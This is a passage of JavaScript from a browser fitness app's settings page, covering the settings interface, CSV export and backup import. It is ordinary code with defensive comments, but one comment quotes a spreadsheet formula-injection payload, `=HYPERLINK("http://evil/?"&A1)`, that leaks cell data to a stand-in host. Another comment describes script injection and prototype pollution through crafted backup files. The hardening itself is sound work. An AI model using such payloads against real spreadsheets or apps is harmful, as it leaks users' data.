  <div>
    <div style="font-weight:500;margin-bottom:2px">${lastExport === 0 ? 'No backup yet — your data only lives in this browser!' : `Last backup was ${Math.floor(daysSince)} days ago.`}</div>
    <div class="fs12"><span style="cursor:pointer;text-decoration:underline;color:var(--fire)" onclick="exportData()">Export now →</span></div>
  </div>
</div>
` : ''}

${(() => {
  // Install-to-phone card. Hidden once running as an installed app.
  if (typeof window !== 'undefined' && window.isStandalone && window.isStandalone()) return '';
  const canPrompt = typeof window !== 'undefined' && window.canInstallApp && window.canInstallApp();
  const ios = typeof window !== 'undefined' && window.isIOS && window.isIOS();
  const body = canPrompt
    ? `<button class="btn btn-fire" onclick="installApp()">📲 Install App</button>
       <div class="muted fs12 mt-2">Adds Forge to your home screen. Core logging works offline after the app has finished loading online.</div>`
    : ios
      ? `<div class="fs13">In Safari, tap <strong>Share → Add to Home Screen</strong>, turn on <strong>Open as Web App</strong> if offered, then tap Add.</div>
         <div class="muted fs12 mt-2">Already have logs in Safari? Export a backup here before installing, open Forge from its new icon online, and import the backup from Settings. Safari logs may not transfer automatically.</div>
         <div class="muted fs12 mt-2">After the first online load, core logging works offline. Videos and maps may still need internet.</div>`
      : `<div class="fs13">In your browser menu, choose <strong>“Install app”</strong> or <strong>“Add to Home Screen.”</strong></div>
         <div class="muted fs12 mt-2">After the first online load, core logging works offline. Videos and maps may still need internet.</div>`;
  return `
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Install on your phone</div>
  ${body}
</div>`;
})()}

<div class="g2 mb24" style="margin-bottom:24px">
  <div class="card">
    <div class="sec-head" style="margin-bottom:16px">Your Profile</div>
    ${profile ? `
      <div style="display:flex;flex-direction:column;gap:10px">
        ${[
          ['Name',       displayName()],
          ['Goal',       goalLabel(profile.goal)],
          ['Level',      levelLabel(profile.level)],
          ['Equipment',  profile.equipment?.replace(/_/g,' ') || '—'],
          ['Days/week',  profile.daysPerWeek],
          ['Bodyweight', profile.weight ? formatWeight(profile.weight) : 'Not set'],
          ['BMR',        profile.bmr  ? `${profile.bmr} kcal/day` : 'Not set'],
          ['TDEE',       profile.tdee ? `${profile.tdee} kcal/day` : 'Not set'],
        ].map(([k,v]) => `
          <div style="display:flex;justify-content:space-between;font-size:13px;padding:8px 0;border-bottom:1px solid var(--border)">
            <span class="muted">${k}</span>
            <span style="font-weight:500">${v}</span>
          </div>
        `).join('')}
      </div>
    ` : '<div class="dim fs13">No profile set</div>'}
  </div>

  <div class="card">
    <div class="sec-head" style="margin-bottom:16px">Actions</div>
    <div style="display:flex;flex-direction:column;gap:10px">
      <button class="btn btn-ghost w100" onclick="navigate('equipment')">🎒 Edit Equipment / Gym Profiles</button>
      <button class="btn btn-ghost w100" onclick="navigate('onboard')">↺ Redo Quiz (New Program)</button>
      <button class="btn btn-ghost w100" onclick="navigate('builder')">✏ Manual Builder</button>
      <button class="btn btn-danger w100" onclick="if(confirm('Reset everything? This cannot be undone.')) { resetProgram(); }">✕ Reset All Data</button>
    </div>
  </div>
</div>

<!-- BACKUP & RESTORE -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:10px">Backup &amp; Restore</div>
  <p class="dim fs13" style="margin-bottom:16px;line-height:1.6">
    Your data lives <strong style="color:var(--text)">only in this browser</strong>.
    Download a backup file to keep your progress safe — and restore it anytime on any device.
  </p>
  <div class="backup-grid">
    <button class="btn-backup" onclick="exportData()">
      <div class="btn-backup-icon">📥</div>
      <div class="btn-backup-label">Save Backup</div>
      <div class="btn-backup-desc">Download all data as JSON</div>
    </button>
    <button class="btn-backup" onclick="document.getElementById('import-file').click()">
      <div class="btn-backup-icon">📤</div>
      <div class="btn-backup-label">Restore Backup</div>
      <div class="btn-backup-desc">Load from a saved file</div>
    </button>
  </div>
  <input type="file" id="import-file" accept=".json" style="display:none" onchange="importData(event)">
  <button class="btn btn-ghost w100" style="margin-top:12px" onclick="openImportDialog()">📲 Import from Strong / Hevy / FitNotes</button>
  <div class="muted fs11" id="last-export-label" style="margin-top:12px">
    ${(() => {
      const ts = localStorage.getItem('forge_last_export');
      return ts
        ? `✓ Last backup: ${new Date(parseInt(ts)).toLocaleDateString('en-US',{month:'short',day:'numeric',year:'numeric'})}`
        : '⚠ No backup yet — export your data!';
    })()}
  </div>

  <div style="margin-top:20px">
    <div class="label" style="margin-bottom:10px">Export CSV</div>
    <div style="display:flex;gap:8px;flex-wrap:wrap">
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('food')">📊 Food Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('sleep')">📊 Sleep Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('activity')">📊 Activity Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('body')">📊 Body Log</button>
      <button class="btn btn-ghost btn-sm" onclick="exportCSV('metrics')">📊 Custom Metrics</button>
    </div>
  </div>
</div>

<!-- APPEARANCE / THEMES -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Appearance</div>
  <div class="theme-picker">
    ${THEMES.map(t => {
      const active = (state.settings?.theme || 'forge') === t.id;
      return `
      <button class="theme-swatch ${active ? 'active' : ''}" onclick="setTheme('${t.id}')" title="${t.name}">
        <div class="swatch-preview">
          <div class="swatch-bg" style="background:${t.bg}"></div>
          <div class="swatch-accent" style="background:${t.accent}"></div>
        </div>
        <div class="swatch-name">${t.name}</div>
        <div class="swatch-desc">${t.desc}</div>
        <div class="swatch-check">✦ Active</div>
      </button>`;
    }).join('')}
  </div>
</div>

<!-- WORKOUT SETTINGS -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Workout Settings</div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:13px;font-weight:500">Default Rest Time</div>
      <div class="muted fs11" style="margin-top:2px">Auto-starts after each logged set</div>
    </div>
    <select class="form-input" aria-label="Default rest time" style="width:120px" onchange="saveRestSetting(this.value)">
      ${[['60','60 sec'],['90','90 sec'],['120','2 min'],['180','3 min'],['300','5 min']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.restSeconds ?? 90) == v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:13px;font-weight:500">Progression Scheme</div>
      <div class="muted fs11" style="margin-top:2px">How the app suggests your next weight</div>
    </div>
    <select class="form-input" aria-label="Progression scheme" style="width:150px" onchange="setProgression(this.value)">
      ${[['double','Double progression'],['linear','Linear (add each time)'],['greyskull','Greyskull LP']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.progression || 'double') === v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:13px;font-weight:500">Weight Units</div>
      <div class="muted fs11" style="margin-top:2px">How weights are shown across the app</div>
    </div>
    <select class="form-input" aria-label="Weight unit" style="width:120px" onchange="setWeightUnit(this.value)">
      ${[['lbs','Pounds (lbs)'],['kg','Kilograms (kg)']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.weightUnit || 'lbs') === v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:13px;font-weight:500">Distance Units</div>
      <div class="muted fs11" style="margin-top:2px">Cardio and activity distances and pace</div>
    </div>
    <select class="form-input" aria-label="Distance unit" style="width:120px" onchange="setDistanceUnit(this.value)">
      ${[['miles','Miles (mi)'],['km','Kilometres (km)']].map(([v,l]) =>
        `<option value="${v}" ${(state.settings?.distanceUnit === 'km' ? 'km' : 'miles') === v ? 'selected' : ''}>${l}</option>`
      ).join('')}
    </select>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:13px;font-weight:500">Forge Rank</div>
      <div class="muted fs11" style="margin-top:2px">XP, levels, daily quests, badges and celebrations</div>
    </div>
    <button class="seg-btn ${state.settings?.gamify !== false ? 'active' : ''}" onclick="setGamify(${state.settings?.gamify === false})">${state.settings?.gamify !== false ? 'On' : 'Off'}</button>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:13px;font-weight:500">Weekly Training Goal</div>
      <div class="muted fs11" style="margin-top:2px">Training days a week that keep your weekly streak alive</div>
    </div>
    <select class="form-input" aria-label="Weekly training goal" style="width:120px" onchange="setWeeklyGoal(this.value)">
      ${[1,2,3,4,5,6,7].map(n => `<option value="${n}" ${weeklyGoal() === n ? 'selected' : ''}>${n} day${n > 1 ? 's' : ''}</option>`).join('')}
    </select>
  </div>
  <form id="training-reminder-form" onsubmit="downloadTrainingReminder(event)" style="padding:12px 0;border-bottom:1px solid var(--border)">
    <div style="font-size:13px;font-weight:500">Weekly Training Reminder</div>
    <p class="muted fs11" style="margin:4px 0 8px">Download a calendar file, then import it into your calendar and check the time and alert there. Fitness Forge doesn’t send these reminders or connect to your calendar.</p>
    <div style="display:flex;align-items:flex-end;flex-wrap:wrap;gap:8px">
      <label class="label" for="training-reminder-day" style="margin:0">Day
        <select id="training-reminder-day" class="form-input" name="day">
          ${TRAINING_REMINDER_DAYS.map(([, name], day) => `<option value="${day}" ${reminder.day === day ? 'selected' : ''}>${name}</option>`).join('')}
        </select>
      </label>
      <label class="label" for="training-reminder-time" style="margin:0">Local time
        <input id="training-reminder-time" class="form-input" name="time" type="time" required value="${reminder.time}">
      </label>
      <button class="seg-btn" type="submit">Download calendar reminder (.ics)</button>
    </div>
    <div id="training-reminder-status" role="status" class="muted fs11" style="margin-top:6px"></div>
  </form>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0;border-bottom:1px solid var(--border)">
    <div>
      <div style="font-size:13px;font-weight:500">Sound</div>
      <div class="muted fs11" style="margin-top:2px">Beeps on timers, set completion & PRs</div>
    </div>
    <button class="seg-btn ${state.settings?.sound !== false ? 'active' : ''}" onclick="toggleSound()">${state.settings?.sound !== false ? 'On' : 'Off'}</button>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0">
    <div>
      <div style="font-size:13px;font-weight:500">Haptics</div>
      <div class="muted fs11" style="margin-top:2px">Vibration on timers, sets & PRs (supported devices)</div>
    </div>
    <button class="seg-btn ${state.settings?.haptics !== false ? 'active' : ''}" onclick="toggleHaptics()">${state.settings?.haptics !== false ? 'On' : 'Off'}</button>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0">
    <div>
      <div style="font-size:13px;font-weight:500">Rest Alerts</div>
      <div class="muted fs11" style="margin-top:2px">Notify me when a rest timer ends while the app is in the background</div>
    </div>
    <button class="seg-btn ${state.settings?.restNotify ? 'active' : ''}" onclick="toggleRestNotify()">${state.settings?.restNotify ? 'On' : 'Off'}</button>
  </div>
  <div style="display:flex;justify-content:space-between;align-items:center;padding:12px 0">
    <div>
      <div style="font-size:13px;font-weight:500">App Tour</div>
      <div class="muted fs11" style="margin-top:2px">Optional walkthrough. It won’t open automatically.</div>
    </div>
    <button class="seg-btn" onclick="replayTour()">Show walkthrough</button>
  </div>
</div>

<!-- BMR / NUTRITION TARGETS -->
<div class="card mb24" style="margin-bottom:24px">
  <div class="sec-head" style="margin-bottom:16px">Nutrition Profile (for calorie targets)</div>
  <div style="display:grid;grid-template-columns:repeat(auto-fill,minmax(160px,1fr));gap:12px;margin-bottom:16px">
    <div>
      <label class="label">Height (ft)</label>
      <input type="number" id="pf-ft" class="form-input" placeholder="5" min="3" max="8" value="${profile?.heightFt || ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Height (in)</label>
      <input type="number" id="pf-in" class="form-input" placeholder="10" min="0" max="11" value="${profile?.heightIn || ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Bodyweight (${weightUnitLabel()})</label>
      <input type="number" id="pf-weight" class="form-input" placeholder="${weightUnitLabel() === 'kg' ? '80' : '180'}" value="${profile?.weight ? toDisplayWeight(profile.weight) : ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Age</label>
      <input type="number" id="pf-age" class="form-input" placeholder="28" min="13" max="100" value="${profile?.age || ''}" style="width:100%;margin-top:4px;box-sizing:border-box">
    </div>
    <div>
      <label class="label">Sex</label>
      <select id="pf-sex" class="form-input" style="width:100%;margin-top:4px">
        <option value="">Select...</option>
        <option value="male"   ${profile?.sex === 'male'   ? 'selected' : ''}>Male</option>
        <option value="female" ${profile?.sex === 'female' ? 'selected' : ''}>Female</option>
      </select>
    </div>
    <div style="grid-column:1/-1">
      <label class="label">Activity Level</label>
      <select id="pf-activity" class="form-input" style="width:100%;margin-top:4px">
        <option value="">Select...</option>
        ${Object.entries(ACTIVITY_MULTIPLIERS).map(([id, a]) => `
          <option value="${id}" ${profile?.activityLevel === id ? 'selected' : ''}>${a.label} — ${a.desc}</option>
        `).join('')}
      </select>
    </div>
  </div>
  <button class="btn btn-fire" onclick="saveBMR()">Calculate &amp; Save BMR/TDEE</button>
  ${profile?.tdee ? `<div class="muted fs12" style="margin-top:8px">Current: BMR ${profile.bmr} kcal · TDEE ${profile.tdee} kcal</div>` : ''}
</div>

<div class="alert alert-neutral">
  <span>ℹ️</span>
  <span class="fs13">All data is stored locally in your browser. Nothing is sent to any server.</span>
</div>
`;
}

// ── GLOBAL HANDLERS ──

window.switchLogTab = (tab) => {
  activeLogTab = tab;
  document.querySelectorAll('.tab-btn').forEach(btn => {
    btn.classList.toggle('active', btn.textContent.toLowerCase().includes(tab));
  });
  const sessEl   = document.getElementById('sessions-section');
  const cardioEl = document.getElementById('cardio-section');
  if (sessEl)   sessEl.style.display   = tab === 'sessions' ? 'block' : 'none';
  if (cardioEl) cardioEl.style.display = tab === 'cardio'   ? 'block' : 'none';
  if (tab === 'cardio') scheduleCardioCharts();
};

window.saveRestSetting = (val) => {
  state.settings.restSeconds = parseInt(val);
  save();
};

window.setProgression = (val) => {
  state.settings.progression = ['double','linear','greyskull'].includes(val) ? val : 'double';
  save();
};

window.toggleSound = () => {
  state.settings.sound = !(state.settings.sound !== false);
  save();
  const el = document.getElementById('page-settings');
  if (el) el.innerHTML = renderSettings();
};

window.toggleHaptics = () => {
  state.settings.haptics = !(state.settings.haptics !== false);
  save();
  // Buzz once when turning on, so the user feels it works.
  if (state.settings.haptics) { try { navigator.vibrate?.(60); } catch {} }
  const el = document.getElementById('page-settings');
  if (el) el.innerHTML = renderSettings();
};

window.toggleRestNotify = async () => {
  const turningOn = !state.settings.restNotify;
  if (turningOn) {
    const perm = await requestNotifyPermission();
    if (perm !== 'granted') {
      alert(perm === 'unsupported'
        ? 'This browser does not support notifications.'
        : 'Notifications are blocked. Enable them for this site in your browser settings, then try again.');
      return;
    }
  }
  state.settings.restNotify = turningOn;
  save();
  const el = document.getElementById('page-settings');
  if (el) el.innerHTML = renderSettings();
};

window.saveBMR = () => {
  const ft       = parseInt(document.getElementById('pf-ft')?.value)       || 0;
  const inches   = parseInt(document.getElementById('pf-in')?.value)       || 0;
  const age      = parseInt(document.getElementById('pf-age')?.value)      || 0;
  const sex      = document.getElementById('pf-sex')?.value;
  const activity = document.getElementById('pf-activity')?.value;
  // Bodyweight lives here too: someone who skipped it during onboarding had
  // no way to set it, and the button reported "BMR: null · TDEE: null".
  const wRaw     = parseFloat(document.getElementById('pf-weight')?.value);
  const weight   = wRaw ? Math.round(toStoredWeight(wRaw)) : 0;

  if (!ft || !age || !sex || !activity || !weight) {
    alert('Please fill in height, bodyweight, age, sex, and activity level.');
    return;
  }
  if (weight < 60 || weight > 700 || age < 13 || age > 100 || ft < 3 || ft > 8 || inches < 0 || inches > 11) {
    alert('Those numbers look off — check height, bodyweight and age.');
    return;
  }

  const heightCm = Math.round((ft * 12 + inches) * 2.54);
  const patches  = { heightFt: ft, heightIn: inches, height: heightCm, age, sex, activityLevel: activity, weight };
  const tmpProfile = { ...state.profile, ...patches };
  const bmr  = calcBMR(tmpProfile);
  const tdee = calcTDEE(bmr, activity);
  const macros = state.profile ? calcMacros(tdee, state.profile.goal, weight) : null;

  updateProfile({ ...patches, bmr, tdee, ...(macros || {}) });

  const btn = document.querySelector('[onclick="saveBMR()"]');
  if (btn) {
    btn.textContent = `✓ Saved! BMR: ${bmr} · TDEE: ${tdee}`;
    btn.style.background = 'var(--forge-green)';
    btn.style.color = 'var(--bg)';
    setTimeout(() => {
      btn.textContent = 'Calculate & Save BMR/TDEE';
      btn.style.background = '';
      btn.style.color = '';
      const el = document.getElementById('page-settings');
      if (el) el.innerHTML = renderSettings();
    }, 2000);
  }
};

window.downloadTrainingReminder = event => {
  event.preventDefault();
  const form = event.currentTarget;
  const status = form.querySelector('#training-reminder-status');
  const options = trainingReminderOptions(form.elements.day.value, form.elements.time.value);
  if (!options) { status.textContent = 'Choose a day and a valid local time.'; return; }
  try {
    const uid = Array.from(crypto.getRandomValues(new Uint8Array(16)), byte => byte.toString(16).padStart(2, '0')).join('');
    const contents = trainingReminderICS(options, new Date(), uid);
    const url = URL.createObjectURL(new Blob([contents], { type: 'text/calendar;charset=utf-8' }));
    const link = document.createElement('a');
    link.href = url;
    link.download = 'fitness-forge-training-reminder.ics';
    document.body.append(link);
    link.click();
    link.remove();
    setTimeout(() => URL.revokeObjectURL(url), 10000);
    state.settings.trainingReminder = options;
    save();
    status.textContent = 'Calendar file downloaded. Import it into your calendar to turn on the reminder. If you already imported an earlier reminder, remove it there to avoid duplicates.';
  } catch {
    status.textContent = 'This browser couldn’t download the calendar file. Try again in your browser tab.';
  }
};

window.exportData = () => {
  const data = JSON.stringify(state, null, 2);
  const blob = new Blob([data], { type: 'application/json' });
  const url  = URL.createObjectURL(blob);
  const a    = document.createElement('a');
  a.href = url;
  a.download = `fitness-forge-backup-${new Date().toISOString().slice(0,10)}.json`;
  a.click();
  URL.revokeObjectURL(url);
  localStorage.setItem('forge_last_export', Date.now());
  // Update label in place without full re-render
  const label = document.getElementById('last-export-label');
  if (label) label.textContent = `✓ Backup saved ${new Date().toLocaleDateString('en-US',{month:'short',day:'numeric',year:'numeric'})}`;
};

window.exportCSV = (type) => {
  // The LOCAL calendar day a timestamp falls on. Slicing the ISO string gives
  // the UTC day, so an 11pm weigh-in in California exported as tomorrow.
  const localDay = (v) => {
    const s = String(v || '');
    if (/^\d{4}-\d{2}-\d{2}$/.test(s)) return s;
    const t = Date.parse(s);
    if (!Number.isFinite(t)) return s.slice(0, 10);
    const d = new Date(t);
    return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
  };
  const exporters = {
    food: () => {
      const rows = [['Date','Meal','Name','Calories','Protein','Carbs','Fat']];
      state.nutritionLog.forEach(day => {
        (day.entries || []).forEach(e => {
          rows.push([day.date, e.meal || '', e.name || '', e.calories || 0, e.protein || 0, e.carbs || 0, e.fat || 0]);
        });
      });
      return rows;
    },
    sleep: () => {
      const rows = [['Date','Bedtime','WakeTime','Duration(h)','Quality','Score','Notes']];
      state.sleepLog.forEach(e => {
        rows.push([e.date, e.bedtime, e.wakeTime, e.durationHours, e.quality, e.score, e.notes || '']);
      });
      return rows;
    },
    body: () => {
      // Canonical units (lbs, inches), labelled, so a re-import or a
      // spreadsheet never has to guess which unit a number was in.
      const M = ['chest','waist','hips','leftArm','rightArm','leftThigh','neck'];
      const rows = [['Date','Weight(lbs)','BodyFat(%)', ...M.map((m) => `${m}(in)`), 'Notes']];
      state.bodyLog.forEach(e => {
        rows.push([localDay(e.date), e.weight ?? '', e.bodyFatPct ?? '',
          ...M.map((m) => e.measurements?.[m] ?? ''), e.notes || '']);
      });
      return rows;
    },
    metrics: () => {
      const rows = [['Date','Metric','Value','Unit']];
      state.metricLog.forEach(e => {
        const d = state.metricDefs[e.metric];
        if (d) rows.push([localDay(e.date), d.name, e.value, d.unit]);
      });
      return rows;
    },
    activity: () => {
      const rows = [['Date','Type','Duration(min)','Intensity','Calories','Distance','HR','Notes']];
      state.activityLog.forEach(e => {
        rows.push([e.date, e.type, e.durationMin, e.intensity, e.calories, e.distance ? `${e.distance} mi` : '', e.hr || '', e.notes || '']);
      });
      return rows;
    },
  };
  const rows = exporters[type]?.();
  if (!rows || rows.length <= 1) { alert('No data to export yet.'); return; }
  // Quoting is not enough on its own: Excel and Sheets still evaluate a cell
  // whose text begins with =, +, - or @, so an exported note of
  // `=HYPERLINK("http://evil/?"&A1)` runs when the file is opened. Prefixing a
  // single quote makes the spreadsheet treat it as text. Notes are the user's
  // own, but they can also arrive from an imported backup or a third-party CSV.
  const csvCell = (c) => {
    const v = String(c ?? '');
    const safe = /^[=+\-@\t\r]/.test(v) ? `'${v}` : v;
    return `"${safe.replace(/"/g, '""')}"`;
  };
  const csv  = rows.map(r => r.map(csvCell).join(',')).join('\n');
  const blob = new Blob([csv], { type: 'text/csv' });
  const url  = URL.createObjectURL(blob);
  const a    = document.createElement('a');
  a.href = url;
  a.download = `fitness-forge-${type}-${new Date().toISOString().slice(0,10)}.csv`;
  a.click();
  URL.revokeObjectURL(url);
};

// Reduce a restored backup to the shape this app writes. Unknown top-level
// keys are dropped rather than carried along: `__proto__`, `constructor` and
// `prototype` among them, so nothing in a backup can reach Object.prototype
// even if a future loader stops using spread.
const BACKUP_KEYS = [
  'onboarded', 'profile', 'program', 'currentPhase', 'currentWeek',
  'workoutLog', 'sessions', 'cardioLog', 'nutritionLog', 'bodyLog', 'sleepLog',
  'activityLog', 'achievements', 'prs', 'customExercises', 'streak', 'settings',
  'gymProfiles', 'activeGymId', 'goalProgram', 'challenge', 'bodyMapTray',
  'bodyMapSel', 'metricDefs', 'metricLog', 'gamify', 'p500',
  // These four were missing — the list said 'fasting', a key the app never
  // writes — so restoring a backup silently dropped the whole fasting history,
  // any fast in progress, HIIT progress and the Overload rotation.
  'fastingLog', 'activeFast', 'hiitState', 'overloadState',
];
function sanitizeBackup(parsed) {
  const out = {};
  for (const k of BACKUP_KEYS) {
    if (!Object.prototype.hasOwnProperty.call(parsed, k)) continue;
    out[k] = parsed[k];
  }
  out.prs = pruneIdMap(out.prs);
  out.customExercises = pruneIdMap(out.customExercises);
  for (const [id, ex] of Object.entries(out.customExercises)) {
    const clean = cleanCustomExercise(ex);
    if (clean) out.customExercises[id] = clean; else delete out.customExercises[id];
  }
  out.metricDefs = cleanMetricDefs(out.metricDefs);
  out.metricLog = cleanMetricLog(out.metricLog, out.metricDefs);
  return out;
}

window.importData = (evt) => {
  const file = evt.target.files?.[0];
  // Clear the picker, or choosing the same file again (after cancelling the
  // confirm, say) fires no change event and nothing happens.
  evt.target.value = '';
  if (!file) return;
  const reader = new FileReader();
  reader.onload = (e) => {
    try {
      const parsed = JSON.parse(e.target.result);
      if (!parsed || typeof parsed !== 'object' || Array.isArray(parsed)) {
        alert('Invalid backup file.'); return;
      }
      if (!parsed.onboarded) { alert('Invalid backup file.'); return; }
      if (!confirm('This will replace ALL current data. Continue?')) return;
      // A backup is an UNTRUSTED file — it is a thing a user can be sent. This
      // path used to write whatever was in it straight to storage, so a
      // crafted `prs` or `customExercises` key ran script in this origin on
      // the next load, with access to every workout, measurement and note.
      // Normalising here means a hostile file is defused before it is stored;
      // the boot scrub in store.js then catches anything restored by an older
      // build that is already sitting in storage.
      localStorage.setItem('fitness_forge_v1', JSON.stringify(sanitizeBackup(parsed)));
      window.location.reload();
    } catch {
      alert('Could not read file. Make sure it\'s a valid Fitness Forge backup.');
    }
  };
  reader.readAsText(file);
};
